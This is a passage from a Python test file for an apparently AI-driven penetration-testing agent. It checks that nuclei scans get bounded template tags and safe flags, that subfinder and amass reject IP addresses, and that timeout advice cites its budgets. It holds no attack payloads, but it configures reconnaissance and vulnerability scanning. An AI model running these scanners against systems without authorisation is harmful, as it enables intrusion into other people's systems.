    assert "Cookie: session=abc" in nuclei_cmd


def test_nuclei_always_gets_a_bounded_template_scope() -> None:
    """No selector means the whole 13,619-template tree and a 90s+ timeout (T5).

    Measured: the r11 acceptance run's three nuclei calls all timed out
    (91s/102s/189s, rc=None) with `-no-stdin` already present, while the same
    target with a bounded tag scope finished in ~19s and returned findings.
    """

    import sys
    from pathlib import Path as P

    sys.path.insert(0, str(P(__file__).resolve().parents[2] / "agent"))
    from core.executor import _DEFAULT_NUCLEI_TEMPLATE_TAGS, _build_nuclei_safe_templates

    tool = type("ToolSpec", (), {"id": "nuclei_fingerprint", "binary": "nuclei", "policy": {}})()

    default_cmd = _build_nuclei_safe_templates(tool, {"target": "http://target"})
    assert "-tags" in default_cmd
    assert default_cmd[default_cmd.index("-tags") + 1] == ",".join(_DEFAULT_NUCLEI_TEMPLATE_TAGS)
    # A tool that reads stdin would hang forever on an inherited pipe.
    assert "-no-stdin" in default_cmd
    assert "-duc" in default_cmd and "-ni" in default_cmd
    assert "-retries" in default_cmd and default_cmd[default_cmd.index("-retries") + 1] == "0"

    narrowed = _build_nuclei_safe_templates(tool, {"target": "http://target", "tags": ["cve"]})
    assert narrowed[narrowed.index("-tags") + 1] == "cve"
    assert default_cmd[default_cmd.index("-tags") + 1] not in narrowed


def test_passive_enumeration_refuses_an_ip_literal() -> None:
    """`subfinder -d 192.168.78.1` can only return warnings (recorded on r11)."""

    import sys
    from pathlib import Path as P

    import pytest

    sys.path.insert(0, str(P(__file__).resolve().parents[2] / "agent"))
    from core.executor import (
        ToolExecutionError,
        _build_amass_passive,
        _build_subfinder_passive,
    )

    tool = type("ToolSpec", (), {"id": "subfinder_passive", "binary": "subfinder", "policy": {}})()

    # A URL is normalised to its hostname instead of being passed through.
    argv = _build_subfinder_passive(tool, {"domain": "https://app.example.test/x?y=1"}).argv
    assert argv[argv.index("-d") + 1] == "app.example.test"

    for bad in ("192.168.78.1", "http://192.168.78.1:9100/", "10.0.0.5"):
        with pytest.raises(ToolExecutionError, match="needs a domain name"):
            _build_subfinder_passive(tool, {"domain": bad})
        with pytest.raises(ToolExecutionError, match="needs a domain name"):
            _build_amass_passive(tool, {"domain": bad})


def test_a_timeout_repair_says_which_budget_it_exceeded() -> None:
    """F30: "retry differently" is useless advice without the numbers."""

    guidance = _failure_repair_guidance(
        "timeout",
        "nuclei_fingerprint",
        {},
        effective_timeout=180,
        timeout_cap=900,
    )
    assert any("nuclei_fingerprint" in item and "180s" in item for item in guidance)

    # An interactive-tool timeout gets the same numbers plus the stdin/background
    # options, because that is the other way that budget gets spent.
    interactive = _failure_repair_guidance(
        "timeout_interactive",
        "kali_bash_exec",
        {},
        effective_timeout=120,
        timeout_cap=360,
    )
    assert any("120s" in item for item in interactive)
    assert any("background" in item for item in interactive)

    # Without budget numbers the advice must not pretend to know them.
    bare = _failure_repair_guidance("timeout", "nuclei_fingerprint", {})
    assert not any("ran past" in item for item in bare)
